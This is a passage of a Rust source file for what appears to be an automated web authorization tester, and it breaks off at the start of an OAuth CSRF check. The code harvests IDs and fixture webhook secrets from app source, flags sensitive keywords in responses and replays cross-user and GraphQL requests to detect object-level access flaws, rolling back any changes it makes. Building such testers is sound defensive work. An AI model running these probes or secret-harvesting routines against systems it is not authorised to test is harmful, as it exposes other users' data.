use std::{
    collections::{BTreeSet, HashMap},
    fs,
    net::SocketAddr,
    path::{Path, PathBuf},
    process::Command,
};

use anyhow::{Context as _, Result, bail, ensure};
use serde::{Deserialize, Serialize};
use sha2::{Digest as _, Sha256};

use crate::{
    auth::Credentials,
    discovery::{DiscoveredRoute, changed_files_since, discover_surface},
    finding::{
        EvidenceRef, EvidenceRole, Finding, RetestResult, RetestTarget, RetestVerdict,
        append_trajectory, ensure_safe_august_dir, http_status, load_finding,
        redact_wire_credentials, replay_finding, replay_request, save_finding, save_findings_list,
        validate_source, write_regression_script,
    },
    sandbox::{create_sandbox, probe_https_via_sandbox, stop_sandbox},
};

#[derive(Clone, Debug, Serialize)]
pub struct RouteProbeSummary {
    pub method: String,
    pub path: String,
    pub source: String,
    pub line: u32,
    pub cross_user_status: Option<u16>,
    pub owner_status: Option<u16>,
    pub verdict: &'static str,
    pub oracle: &'static str,
}

#[derive(Clone, Debug, Serialize)]
pub struct AttackOutcome {
    pub exposed: bool,
    pub routes_discovered: usize,
    pub routes_probed: usize,
    pub exposed_count: usize,
    pub primary_finding_path: Option<PathBuf>,
    pub findings_list_path: Option<PathBuf>,
    pub model_note: Option<String>,
    pub probes: Vec<RouteProbeSummary>,
    pub findings: Vec<Finding>,
    pub summary: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub regression_scripts: Vec<PathBuf>,
}

#[derive(Clone, Debug, Serialize)]
pub struct FixOutcome {
    pub applied: bool,
    pub attempts_used: usize,
    pub source_file: String,
    pub explanation: String,
    pub old_code: String,
    pub new_code: String,
    pub patch_sha256: String,
    pub backup_path: Option<PathBuf>,
    pub retest: Option<RetestResult>,
}

#[derive(Deserialize)]
struct ModelPatchProposal {
    old_code: String,
    new_code: String,
    explanation: String,
}

fn build_wire_request(
    method: &str,
    address: SocketAddr,
    route_path: &str,
    actor_header: Option<&str>,
    json_body: Option<&str>,
) -> Result<String> {
    ensure!(
        route_path.starts_with('/')
            && !route_path.starts_with("//")
            && !route_path.chars().any(char::is_control),
        "Route path must start with a single '/' and contain no control characters"
    );
    let clean_method = match method.to_ascii_uppercase().as_str() {
        "GET" | "POST" | "PUT" | "PATCH" | "DELETE" | "HEAD" => method.to_ascii_uppercase(),
        _ => "GET".to_string(),
    };
    let mut header_block = format!("{clean_method} {route_path} HTTP/1.1\r\nHost: {address}\r\n");
    if let Some(raw_header) = actor_header {
        let (header_name, header_value) = raw_header
            .split_once(':')
            .context("Actor header must use 'Header-Name: value' format")?;
        let clean_name = header_name.trim();
        let clean_value = header_value.trim();
        ensure!(
            !clean_name.is_empty()
                && clean_name
                    .bytes()
                    .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-')
                && !clean_value.chars().any(char::is_control),
            "Invalid actor HTTP header"
        );
        ensure!(
            !["host", "connection", "content-length", "transfer-encoding", "expect", "upgrade"]
                .iter()
                .any(|blocked| clean_name.eq_ignore_ascii_case(blocked)),
            "Actor header cannot override Host, Connection, or body framing headers"
        );
        header_block.push_str(&format!("{clean_name}: {clean_value}\r\n"));
    }
    if let Some(body) = json_body {
        header_block.push_str("Content-Type: application/json\r\n");
        header_block.push_str(&format!("Content-Length: {}\r\n", body.len()));
        header_block.push_str("Connection: close\r\n\r\n");
        header_block.push_str(body);
    } else {
        header_block.push_str("Connection: close\r\n\r\n");
    }
    Ok(header_block)
}

fn http_body(raw_response: &str) -> &str {
    raw_response
        .split_once("\r\n\r\n")
        .map(|(_, body)| body)
        .unwrap_or("")
}

fn route_pattern_matches_concrete(pattern: &str, concrete: &str) -> bool {
    let p_segs: Vec<&str> = pattern.split('/').filter(|s| !s.is_empty()).collect();
    let c_segs: Vec<&str> = concrete.split('/').filter(|s| !s.is_empty()).collect();
    if p_segs.len() != c_segs.len() {
        return false;
    }
    p_segs.iter().zip(c_segs.iter()).all(|(p, c)| {
        let is_param = (p.starts_with('[') && p.ends_with(']'))
            || (p.starts_with('{') && p.ends_with('}'))
            || (p.starts_with('<') && p.ends_with('>'))
            || (p.starts_with(':') && p.len() > 1)
            || *p == "*";
        is_param || p == c
    })
}

fn locate_default_source(root: &Path, route_hint: &str) -> Result<(String, u32)> {
    let surface = discover_surface(root, "2002", None)?;
    // 1. Exact pattern or probe_path match first
    if let Some(matched) = surface
        .routes
        .iter()
        .find(|item| item.pattern == route_hint || item.probe_path == route_hint)
    {
        return Ok((matched.source.clone(), matched.line));
    }
    // 2. Structural segment-by-segment match (e.g. /admin/users/1002 -> /admin/users/<user_id>)
    if let Some(matched) = surface
        .routes
        .iter()
        .find(|item| route_pattern_matches_concrete(&item.pattern, route_hint))
    {
        return Ok((matched.source.clone(), matched.line));
    }

    let candidates = [
        "src/main.rs",
        "src/lib.rs",
        "app.py",
        "server.py",
        "src/index.ts",
        "src/server.ts",
    ];
    let token = route_hint
        .split('/')
        .find(|segment| !segment.is_empty())
        .unwrap_or("");

    for rel in candidates {
        let full = root.join(rel);
        if full.is_file() {
            let content = fs::read_to_string(&full).unwrap_or_default();
            if !token.is_empty()
                && let Some((idx, _)) = content
                    .lines()
                    .enumerate()
                    .find(|(_, line)| line.contains(&format!("/{token}")))
            {
                return Ok((rel.to_string(), (idx + 1) as u32));
            }
            return Ok((rel.to_string(), 1));
        }
    }
    bail!("Could not auto-detect source file; pass --source <relative/path:line>")
}

fn parse_source_arg(root: &Path, source_arg: Option<&str>, route_path: &str) -> Result<(String, u32)> {
    let Some(raw) = source_arg else {
        return locate_default_source(root, route_path);
    };
    let (file_part, line_part) = raw
        .rsplit_once(':')
        .context("--source must use 'relative/file.ext:line' format")?;
    let line_number: u32 = line_part
        .parse()
        .context("Source line number must be a positive integer")?;
    ensure!(line_number > 0, "Source line number must be >= 1");
    validate_source(root, file_part)?;
    Ok((file_part.to_string(), line_number))
}

fn call_cybercart_completion(
    credentials: &Credentials,
    model: &str,
    system_prompt: &str,
    user_prompt: &str,
    max_tokens: u32,
) -> Result<String> {
    crate::llm::chat_completion_text(credentials, model, system_prompt, user_prompt, max_tokens)
}

fn extract_actor_identifier(actor_header: &str) -> Option<String> {
    let (_, raw_val) = actor_header.split_once(':')?;
    let val = raw_val.trim();
    if val.is_empty() {
        return None;
    }
    let last_tok = val.split_whitespace().last().unwrap_or(val);
    if !last_tok.is_empty()
        && last_tok.len() <= 36
        && last_tok
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
    {
        Some(last_tok.to_string())
    } else {
        None
    }
}

fn is_public_health_like(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    let trimmed = lower.trim_end_matches('/');
    matches!(
        trimmed,
        "/health"
            | "/healthz"
            | "/ready"
            | "/readyz"
            | "/live"
            | "/livez"
            | "/ping"
            | "/metrics"
            | "/status"
            | "/version"
            | "/openapi.json"
            | "/docs"
    ) || trimmed.ends_with("/health")
        || trimmed.ends_with("/healthz")
        || trimmed.starts_with("/public/")
}

fn body_looks_sensitive(body: &str) -> bool {
    let lower = body.to_ascii_lowercase();
    [
        "secret",
        "password",
        "token",
        "api_key",
        "apikey",
        "sk_live",
        "sk_test",
        "private",
        "draft",
        "passport",
        "ssn",
        "credit_card",
        "email",
        "salary",
        "admin",
        "owner",
        "invoice",
        "document",
    ]
    .iter()
    .any(|k| lower.contains(k))
}

fn base64url_encode(input: &[u8], pad: bool) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let mut out = String::with_capacity(input.len().div_ceil(3) * 4);
    for chunk in input.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
        let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
        let triple = (b0 << 16) | (b1 << 8) | b2;
        out.push(TABLE[((triple >> 18) & 0x3f) as usize] as char);
        out.push(TABLE[((triple >> 12) & 0x3f) as usize] as char);
        if chunk.len() > 1 {
            out.push(TABLE[((triple >> 6) & 0x3f) as usize] as char);
        } else if pad {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(TABLE[(triple & 0x3f) as usize] as char);
        } else if pad {
            out.push('=');
        }
    }
    out
}

fn is_uuid_token(s: &str) -> bool {
    if s.len() != 36 {
        return false;
    }
    let bytes = s.as_bytes();
    for (idx, &b) in bytes.iter().enumerate() {
        if matches!(idx, 8 | 13 | 18 | 23) {
            if b != b'-' {
                return false;
            }
        } else if !b.is_ascii_hexdigit() {
            return false;
        }
    }
    true
}

fn extract_uuids_from_str(text: &str) -> Vec<String> {
    let mut found = Vec::new();
    let bytes = text.as_bytes();
    if bytes.len() < 36 {
        return found;
    }
    let mut idx = 0;
    while idx + 36 <= bytes.len() {
        if bytes[idx].is_ascii_hexdigit()
            && let Some(slice) = text.get(idx..idx + 36)
            && is_uuid_token(slice)
        {
            let s = slice.to_string();
            if !found.contains(&s) {
                found.push(s);
            }
            idx += 36;
            continue;
        }
        idx += 1;
    }
    found
}

fn hmac_sha256_hex(key: &[u8], message: &[u8]) -> String {
    let mut k_block = [0u8; 64];
    if key.len() > 64 {
        let mut h = Sha256::new();
        h.update(key);
        let digest = h.finalize();
        k_block[..32].copy_from_slice(&digest);
    } else {
        k_block[..key.len()].copy_from_slice(key);
    }
    let mut ipad = [0x36u8; 64];
    let mut opad = [0x5cu8; 64];
    for i in 0..64 {
        ipad[i] ^= k_block[i];
        opad[i] ^= k_block[i];
    }
    let mut inner = Sha256::new();
    inner.update(ipad);
    inner.update(message);
    let inner_digest = inner.finalize();

    let mut outer = Sha256::new();
    outer.update(opad);
    outer.update(inner_digest);
    hex::encode(outer.finalize())
}

fn build_wire_request_with_headers(
    method: &str,
    address: SocketAddr,
    route_path: &str,
    extra_headers: &[(&str, &str)],
    json_body: Option<&str>,
) -> Result<String> {
    ensure!(
        route_path.starts_with('/')
            && !route_path.starts_with("//")
            && !route_path.chars().any(char::is_control),
        "Route path must start with a single '/' and contain no control characters"
    );
    let clean_method = match method.to_ascii_uppercase().as_str() {
        "GET" | "POST" | "PUT" | "PATCH" | "DELETE" | "HEAD" => method.to_ascii_uppercase(),
        _ => "GET".to_string(),
    };
    let mut header_block = format!("{clean_method} {route_path} HTTP/1.1\r\nHost: {address}\r\n");
    for &(name, val) in extra_headers {
        let clean_name = name.trim();
        let clean_value = val.trim();
        ensure!(
            !clean_name.is_empty()
                && clean_name
                    .bytes()
                    .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-')
                && !clean_value.chars().any(char::is_control),
            "Invalid custom HTTP header"
        );
        header_block.push_str(&format!("{clean_name}: {clean_value}\r\n"));
    }
    if let Some(body) = json_body {
        header_block.push_str("Content-Type: application/json\r\n");
        header_block.push_str(&format!("Content-Length: {}\r\n", body.len()));
        header_block.push_str("Connection: close\r\n\r\n");
        header_block.push_str(body);
    } else {
        header_block.push_str("Connection: close\r\n\r\n");
    }
    Ok(header_block)
}

#[derive(Clone, Debug, Default)]
struct HarvestedContext {
    uuids: Vec<String>,
    actor_uuids: HashMap<String, String>,
    owner_resource_uuids: HashMap<String, Vec<String>>,
    actor_tenants: HashMap<String, String>,
    tenant_records: HashMap<String, Vec<String>>,
    slugs: Vec<String>,
    small_ints: Vec<String>,
    resource_ints: Vec<String>,
    graphql_ops: Vec<(String, bool)>,
    privileged_subs: Vec<String>,
    webhook_secrets: Vec<String>,
    redirect_paths: Vec<String>,
    minted_tokens: Vec<String>,
    session_cookies: Vec<(String, String)>,
    query_params: Vec<String>,
    mint_requests: Vec<String>,
    login_requests: Vec<String>,
}

fn harvest_context_from_sources(
    root: &Path,
    candidates: &[DiscoveredRoute],
    actor_a_id: Option<&str>,
    owner_b_id: Option<&str>,
) -> HarvestedContext {
    let mut ctx = HarvestedContext::default();
    let mut visited_files = BTreeSet::new();
    for route in candidates {
        visited_files.insert(route.source.clone());
        let lp = route.pattern.to_ascii_lowercase();
        if lp.contains("redirect") && !route.has_param && !ctx.redirect_paths.contains(&route.probe_path) {
            ctx.redirect_paths.push(route.probe_path.clone());
        }
    }
    for fallback in ["app.py", "server.py", "main.py", "src/index.ts", "src/server.ts", "src/main.rs"] {
        visited_files.insert(fallback.to_string());
    }

    for rel in visited_files.into_iter().take(40) {
        let full = root.join(&rel);
        let Ok(meta) = fs::metadata(&full) else {
            continue;
        };
        if !meta.is_file() || meta.len() > 256_000 {
            continue;
        }
        let Ok(content) = fs::read_to_string(&full) else {
            continue;
        };

        for line in content.lines() {
            let line_uuids = extract_uuids_from_str(line);
            for u in &line_uuids {
                if !ctx.uuids.contains(u) {
                    ctx.uuids.push(u.clone());
                }
            }
            if !line_uuids.is_empty() {
                for actor_opt in [actor_a_id, owner_b_id].into_iter().flatten() {
                    if line.contains(&format!("\"{actor_opt}\""))
                        || line.contains(&format!("'{actor_opt}'"))
                    {
                        if line.contains("\"owner\"") || line.contains("'owner'") {
                            let entry = ctx
                                .owner_resource_uuids
                                .entry(actor_opt.to_string())
                                .or_default();
                            for u in &line_uuids {
                                if !entry.contains(u) {
                                    entry.push(u.clone());
                                }
                            }
                        } else {
                            ctx.actor_uuids
                                .entry(actor_opt.to_string())
                                .or_insert_with(|| line_uuids[0].clone());
                        }
                    }
                }
            }

            if (line.contains("\"admin\"") || line.contains("'admin'"))
                && let Some(q1) = line.find(['"', '\''])
            {
                let quote_ch = line.as_bytes()[q1] as char;
                if let Some(q2) = line[q1 + 1..].find(quote_ch) {
                    let tok = &line[q1 + 1..q1 + 1 + q2];
                    if !tok.is_empty()
                        && tok.len() <= 24
                        && tok != "admin"
                        && tok != "role"
                        && tok.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
                        && !ctx.privileged_subs.contains(&tok.to_string())
                    {
                        ctx.privileged_subs.push(tok.to_string());
                    }
                }
            }

            // Harvest actor -> tenant bindings (`"alice": {"id": "alice", "tenant": "alpha", ...}`)
            for actor_opt in [actor_a_id, owner_b_id].into_iter().flatten() {
                if (line.contains(&format!("\"{actor_opt}\"")) || line.contains(&format!("'{actor_opt}'")))
                    && let Some(tpos) = line.find("\"tenant\"").or_else(|| line.find("'tenant'"))
                {
                    let after_t = &line[tpos + 8..];
                    if let Some(colon) = after_t.find(':') {
                        let val_slice = after_t[colon + 1..].trim_start();
                        if let Some(qch) = val_slice.chars().next().filter(|&c| c == '"' || c == '\'')
                            && let Some(endq) = val_slice[1..].find(qch)
                        {
                            let ten = &val_slice[1..1 + endq];
                            if !ten.is_empty() {
                                ctx.actor_tenants.insert(actor_opt.to_string(), ten.to_string());
                            }
                        }
                    }
                }
            }

            // Harvest local fixture webhook HMAC secret (`WEBHOOK_SECRET = b"..."` or `"..."`)
            if line.to_ascii_uppercase().contains("WEBHOOK_SECRET")
                && let Some((_, rhs)) = line.split_once('=')
            {
                let trimmed_rhs = rhs.trim().trim_start_matches('b');
                if let Some(qch) = trimmed_rhs.chars().next().filter(|&c| c == '"' || c == '\'')
                    && let Some(endq) = trimmed_rhs[1..].find(qch)
                {
                    let sec = &trimmed_rhs[1..1 + endq];
                    if !sec.is_empty() && sec.len() <= 128 && !ctx.webhook_secrets.contains(&sec.to_string()) {
                        ctx.webhook_secrets.push(sec.to_string());
                    }
                }
            }

            // Harvest query parameter names (`request.args.get("tenant"`, `request.GET.get("x"`, `c.query("x"`, `req.query.x`)
            for pat in ["request.args.get(", "request.GET.get(", "c.query(", "c.Query(", "c.queryParam("] {
                let mut scan = line;
                while let Some(pos) = scan.find(pat) {
                    let after = &scan[pos + pat.len()..];
                    let after_trim = after.trim_start();
                    if let Some(qc) = after_trim.chars().next().filter(|&c| c == '"' || c == '\'')
                        && let Some(endq) = after_trim[1..].find(qc)
                    {
                        let name = &after_trim[1..1 + endq];
                        if !name.is_empty()
                            && name.len() <= 32
                            && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
                            && !ctx.query_params.contains(&name.to_string())
                        {
                            ctx.query_params.push(name.to_string());
                        }
                    }
                    scan = &scan[pos + pat.len()..];
                }
            }
            if let Some(pos) = line.find("req.query.") {
                let after = &line[pos + "req.query.".len()..];
                let name: String = after
                    .chars()
                    .take_while(|c| c.is_ascii_alphanumeric() || *c == '_')
                    .collect();
                if !name.is_empty() && name.len() <= 32 && !ctx.query_params.contains(&name) {
                    ctx.query_params.push(name);
                }
            }

            // Harvest nested map keys such as `"alpha": {1: {101: ...}}` or `"beta": {"rec-beta-1": {...}}`
            let trimmed = line.trim();
            if trimmed.contains(": {") {
                let is_actor_row = !line_uuids.is_empty()
                    || trimmed.contains("\"role\"")
                    || trimmed.contains("'role'");
                if !is_actor_row
                    && let Some(rest) = trimmed.strip_prefix('"').or_else(|| trimmed.strip_prefix('\''))
                    && let Some(end_q) = rest.find(['"', '\''])
                {
                    let slug = &rest[..end_q];
                    if !slug.is_empty()
                        && slug.len() <= 24
                        && slug.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
                        && !matches!(slug, "id" | "role" | "uuid" | "owner" | "body" | "title" | "data" | "error")
                    {
                        if !ctx.slugs.contains(&slug.to_string()) {
                            ctx.slugs.push(slug.to_string());
                        }
                        // Also harvest inner string record key (`"beta": {"rec-beta-1": {`)
                        let after_outer = &rest[end_q + 1..];
                        if let Some(brace_pos) = after_outer.find('{') {
                            let inner = after_outer[brace_pos + 1..].trim_start();
                            if let Some(iq) = inner.chars().next().filter(|&c| c == '"' || c == '\'')
                                && let Some(iend) = inner[1..].find(iq)
                            {
                                let rec_id = &inner[1..1 + iend];
                                if !rec_id.is_empty()
                                    && rec_id.len() <= 48
                                    && !matches!(rec_id, "owner" | "body" | "title" | "id")
                                {
                                    let list = ctx.tenant_records.entry(slug.to_string()).or_default();
                                    if !list.contains(&rec_id.to_string()) {
                                        list.push(rec_id.to_string());
                                    }
                                }
                            }
                        }
                    }
                }

                // Scan integer keys followed by `:` inside `{...:`
                let mut cur = 0;
                let b = trimmed.as_bytes();
                while cur < b.len() {
                    if b[cur].is_ascii_digit() {
                        let start = cur;
                        while cur < b.len() && b[cur].is_ascii_digit() {
                            cur += 1;
                        }
                        if cur < b.len() && b[cur] == b':' {
                            let num_str = &trimmed[start..cur];
                            if let Ok(val) = num_str.parse::<u32>() {
                                if (1..100).contains(&val) {
                                    if !ctx.small_ints.contains(&num_str.to_string()) {
                                        ctx.small_ints.push(num_str.to_string());
                                    }
                                } else if val >= 100 && !ctx.resource_ints.contains(&num_str.to_string()) {
                                    ctx.resource_ints.push(num_str.to_string());
                                }
                            }
                        }
                    } else {
                        cur += 1;
                    }
                }
            }

            // Harvest GraphQL operation names checked in handler lines (e.g. `"updateDocument" in query`)
            if line.contains("in query") || line.contains("operationName") || line.contains("@Mutation") || line.contains("@Query") {
                let mut rem = line;
                while let Some(q1) = rem.find(['"', '\'']) {
                    let qc = rem.as_bytes()[q1] as char;
                    let after = &rem[q1 + 1..];
                    let Some(q2) = after.find(qc) else {
                        break;
                    };
                    let token = &after[..q2];
                    if token.len() >= 3
                        && token.len() <= 40
                        && token.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                        && !matches!(token, "query" | "mutation" | "variables" | "data" | "errors" | "id" | "body" | "owner" | "Query" | "Mutation")
                    {
                        let lower_t = token.to_ascii_lowercase();
                        let is_mut = lower_t.starts_with("update")
                            || lower_t.starts_with("create")
                            || lower_t.starts_with("delete")
                            || lower_t.starts_with("set")
                            || lower_t.starts_with("mutate")
                            || line.contains("@Mutation");
                        let pair = (token.to_string(), is_mut);
                        if !ctx.graphql_ops.contains(&pair) {
                            ctx.graphql_ops.push(pair);
                        }
                    }
                    rem = &after[q2 + 1..];
                }
            }
        }
    }

    if ctx.privileged_subs.is_empty() {
        ctx.privileged_subs.push("admin".to_string());
    }
    ctx
}

fn is_param_segment(seg: &str) -> bool {
    (seg.starts_with('[') && seg.ends_with(']'))
        || (seg.starts_with('{') && seg.ends_with('}'))
        || (seg.starts_with('<') && seg.ends_with('>'))
        || (seg.starts_with(':') && seg.len() > 1)
        || seg == "*"
}

fn count_route_params(pattern: &str) -> usize {
    pattern
        .split('/')
        .filter(|s| !s.is_empty() && is_param_segment(s))
        .count()
}

fn candidate_probe_paths(
    candidate: &DiscoveredRoute,
    owner_id: Option<&str>,
    sample_id: &str,
    harvested: &HarvestedContext,
) -> Vec<String> {
    if !candidate.has_param {
        return vec![candidate.probe_path.clone()];
    }
    let mut paths = Vec::new();
    let push_unique = |list: &mut Vec<String>, val: String| {
        if !list.contains(&val) {
            list.push(val);
        }
    };

    let owner_uuid = owner_id.and_then(|oid| harvested.actor_uuids.get(oid).map(String::as_str));
    let owner_doc_uuids = owner_id
        .and_then(|oid| harvested.owner_resource_uuids.get(oid))
        .cloned()
        .unwrap_or_default();

    let substitute_with = |user_val: &str, resource_val: &str| -> String {
        let mut segs = Vec::new();
        for seg in candidate.pattern.split('/') {
            if seg.is_empty() {
                continue;
            }
            if is_param_segment(seg) {
                let lower = seg.to_ascii_lowercase();
                if lower.contains("user") {
                    if lower.contains("uuid") {
                        segs.push(owner_uuid.unwrap_or(user_val).to_string());
                    } else {
                        segs.push(user_val.to_string());
                    }
                } else if lower.contains("draft") && resource_val == "__semantic__" {
                    segs.push("draft-1".to_string());
                } else if resource_val == "__semantic__" {
                    segs.push(sample_id.to_string());
                } else {
                    segs.push(resource_val.to_string());
                }
            } else {
                segs.push(seg.to_string());
            }
        }
        format!("/{}", segs.join("/"))
    };

    let default_user = owner_id.unwrap_or(sample_id);

    // 1. Explicit sample_id semantic substitution first
    push_unique(&mut paths, substitute_with(default_user, "__semantic__"));
    push_unique(&mut paths, substitute_with(default_user, sample_id));

    // 2. Harvested owner-bound UUIDs (crucial when --sample-id was left at numeric default)
    for doc_uuid in &owner_doc_uuids {
        push_unique(&mut paths, substitute_with(default_user, doc_uuid));
    }
    for u in harvested.uuids.iter().take(6) {
        push_unique(&mut paths, substitute_with(default_user, u));
    }

    // 3. Default candidate.probe_path and numeric fallbacks
    push_unique(&mut paths, candidate.probe_path.clone());
    push_unique(&mut paths, substitute_with(default_user, "1"));
    push_unique(&mut paths, substitute_with(default_user, "2"));

    paths
}

fn extract_json_string_field(body: &str, key: &str) -> Option<String> {
    let parsed: serde_json::Value = serde_json::from_str(body).ok()?;
    if let Some(s) = parsed.get(key).and_then(serde_json::Value::as_str) {
        return Some(s.to_string());
    }
    if let Some(obj) = parsed.as_object() {
        for v in obj.values() {
            if let Some(s) = v.get(key).and_then(serde_json::Value::as_str) {
                return Some(s.to_string());
            }
        }
    }
    None
}

fn extract_json_bool_field(body: &str, key: &str) -> Option<bool> {
    let parsed: serde_json::Value = serde_json::from_str(body).ok()?;
    if let Some(b) = parsed.get(key).and_then(serde_json::Value::as_bool) {
        return Some(b);
    }
    if let Some(obj) = parsed.as_object() {
        for v in obj.values() {
            if let Some(b) = v.get(key).and_then(serde_json::Value::as_bool) {
                return Some(b);
            }
        }
    }
    None
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct CleanupRollbackResult {
    cleanup_failed: bool,
    status: Option<u16>,
    warning: Option<String>,
}

fn execute_verified_rollback(
    address: SocketAddr,
    method: &str,
    path: &str,
    auth_header: Option<&str>,
    payload: Option<&str>,
    context_label: &str,
) -> CleanupRollbackResult {
    let response_result = build_wire_request(method, address, path, auth_header, payload)
        .and_then(|req| replay_request(address, &req))
        .map(|resp| {
            let status = http_status(&resp);
            (status, resp)
        });

    let outcome = match response_result {
        Ok((Some(code @ 200..=299), _)) => CleanupRollbackResult {
            cleanup_failed: false,
            status: Some(code),
            warning: None,
        },
        Ok((status, _)) => CleanupRollbackResult {
            cleanup_failed: true,
            status,
            warning: Some(format!(
                "cleanup_failed: rollback for {context_label} ({method} {path}) returned HTTP {}",
                status.map_or_else(|| "none".to_string(), |s| s.to_string())
            )),
        },
        Err(err) => CleanupRollbackResult {
            cleanup_failed: true,
            status: None,
            warning: Some(format!(
                "cleanup_failed: rollback for {context_label} ({method} {path}) errored: {err}"
            )),
        },
    };

    if outcome.cleanup_failed
        && let Some(warn) = &outcome.warning
    {
        eprintln!(
            "august: WARNING: {warn} — manual verification of staging account/resource state required!"
        );
    }
    outcome
}

fn build_mass_assignment_rollback_payload(
    baseline_role: &str,
    baseline_is_admin: Option<bool>,
    baseline_is_admin_camel: Option<bool>,
) -> String {
    let mut map = serde_json::Map::new();
    map.insert(
        "role".to_string(),
        serde_json::Value::String(baseline_role.to_string()),
    );
    map.insert(
        "is_admin".to_string(),
        serde_json::Value::Bool(baseline_is_admin.unwrap_or(false)),
    );
    map.insert(
        "isAdmin".to_string(),
        serde_json::Value::Bool(baseline_is_admin_camel.unwrap_or(false)),
    );
    serde_json::Value::Object(map).to_string()
}

fn try_graphql_bola_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
    actor_a_header: &str,
    actor_b_header: &str,
    sample_id: &str,
    harvested: &HarvestedContext,
    title_override: Option<&str>,
) -> Result<Option<(RouteProbeSummary, Finding)>> {
    let owner_id = extract_actor_identifier(actor_b_header);
    let actor_a_id = extract_actor_identifier(actor_a_header);

    let mut target_ids: Vec<String> = Vec::new();
    if is_uuid_token(sample_id) {
        target_ids.push(sample_id.to_string());
    }
    if let Some(oid) = owner_id.as_deref()
        && let Some(owner_docs) = harvested.owner_resource_uuids.get(oid)
    {
        for d in owner_docs {
            if !target_ids.contains(d) {
                target_ids.push(d.clone());
            }
        }
    }
    for u in harvested.uuids.iter().take(4) {
        if !target_ids.contains(u) {
            target_ids.push(u.clone());
        }
    }
    if !target_ids.contains(&sample_id.to_string()) {
        target_ids.push(sample_id.to_string());
    }

    let mut ops = harvested.graphql_ops.clone();
    // Prefer testing mutations first if present, then queries
    ops.sort_by_key(|(_, is_mut)| !*is_mut);
    if ops.is_empty() {
        ops.push(("updateDocument".to_string(), true));
        ops.push(("document".to_string(), false));
    }

    for doc_id in target_ids.iter().take(5) {
        // Capture baseline read as owner first (so we can restore if a mutation succeeds)
        let read_payload = serde_json::json!({
            "query": "query GetDoc($id: ID!) { document(id: $id) { id owner body } }",
            "variables": { "id": doc_id }
        })
        .to_string();
        let owner_read_req = build_wire_request(
            "POST",
            address,
            &candidate.probe_path,
            Some(actor_b_header),
            Some(&read_payload),
        )?;
        let owner_read_resp = replay_request(address, &owner_read_req)?;
        let original_body = serde_json::from_str::<serde_json::Value>(http_body(&owner_read_resp).trim())
            .ok()
            .and_then(|v| {
                v.pointer("/data/document/body")
                    .and_then(serde_json::Value::as_str)
                    .map(ToString::to_string)
            });

        for (op_name, is_mutation) in &ops {
            let probe_marker = "august-graphql-bola-check";
            let gql_payload = if *is_mutation {
                serde_json::json!({
                    "query": format!("mutation Probe($id: ID!, $body: String) {{ {op_name}(id: $id, body: $body) {{ id owner body }} }}"),
                    "variables": { "id": doc_id, "body": probe_marker }
                })
                .to_string()
            } else {
                serde_json::json!({
                    "query": format!("query Probe($id: ID!) {{ {op_name}(id: $id) {{ id owner body }} }}"),
                    "variables": { "id": doc_id }
                })
                .to_string()
            };

            let unauth_req = build_wire_request(
                "POST",
                address,
                &candidate.probe_path,
                None,
                Some(&gql_payload),
            )?;
            let unauth_resp = replay_request(address, &unauth_req)?;
            let unauth_status = http_status(&unauth_resp);

            let cross_req = build_wire_request(
                "POST",
                address,
                &candidate.probe_path,
                Some(actor_a_header),
                Some(&gql_payload),
            )?;
            let cross_resp = replay_request(address, &cross_req)?;
            let cross_status = http_status(&cross_resp);
            let cross_body = http_body(&cross_resp).trim();

            if cross_status == Some(200)
                && matches!(unauth_status, Some(401 | 403))
                && let Ok(parsed) = serde_json::from_str::<serde_json::Value>(cross_body)
                && parsed.get("errors").is_none()
                && let Some(data) = parsed.get("data")
                && data.get("__typename").is_none()
            {
                let data_str = data.to_string();
                let belongs_to_other = match (&owner_id, &actor_a_id) {
                    (Some(oid), _) if data_str.contains(oid) => true,
                    (_, Some(aid)) if !data_str.contains(aid) && data_str.contains(doc_id) => true,
                    _ => data_str.contains(probe_marker),
                };

                // Restore original document body if we mutated it and verify rollback succeeded
                let mut evidence_refs = Vec::new();
                if *is_mutation
                    && let Some(orig) = &original_body
                {
                    let restore_payload = serde_json::json!({
                        "query": format!("mutation Restore($id: ID!, $body: String) {{ {op_name}(id: $id, body: $body) {{ id }} }}"),
                        "variables": { "id": doc_id, "body": orig }
                    })
                    .to_string();
                    let rb = execute_verified_rollback(
                        address,
                        "POST",
                        &candidate.probe_path,
                        Some(actor_b_header),
                        Some(&restore_payload),
                        &format!("GraphQL mutation {op_name} on doc {doc_id}"),
                    );
                    if let Some(warn) = rb.warning {
                        evidence_refs.push(EvidenceRef {
                            tx_id: 0,
                            role: EvidenceRole::Supporting,
                            note: warn,
                        });
                    }
                }

                if belongs_to_other {
                    let title = title_override.map(ToString::to_string).unwrap_or_else(|| {
                        format!(
                            "GraphQL {} BOLA on POST {} ({op_name})",
                            if *is_mutation { "mutation" } else { "query" },
                            candidate.probe_path
                        )
                    });
                    let finding = Finding {
                        title,
                        request: cross_req,
                        response: cross_resp,
                        source: candidate.source.clone(),
                        line: candidate.line,
                        severity: Some("high".to_string()),
                        category: Some("graphql_bola".to_string()),
                        evidence_refs,
                        chain_setup: Vec::new(),
                        retest: Some(RetestTarget {
                            address,
                            owner_request: owner_read_req,
                        }),
                    };
                    return Ok(Some((
                        RouteProbeSummary {
                            method: "POST".to_string(),
                            path: candidate.probe_path.clone(),
                            source: candidate.source.clone(),
                            line: candidate.line,
                            cross_user_status: cross_status,
                            owner_status: http_status(&owner_read_resp),
                            verdict: "exposed",
                            oracle: "graphql_bola",
                        },
                        finding,
                    )));
                }
            }
        }
    }
    Ok(None)
}

fn try_oauth_callback_csrf_oracle(
    address: SocketAddr,
    candidate: &DiscoveredRoute,
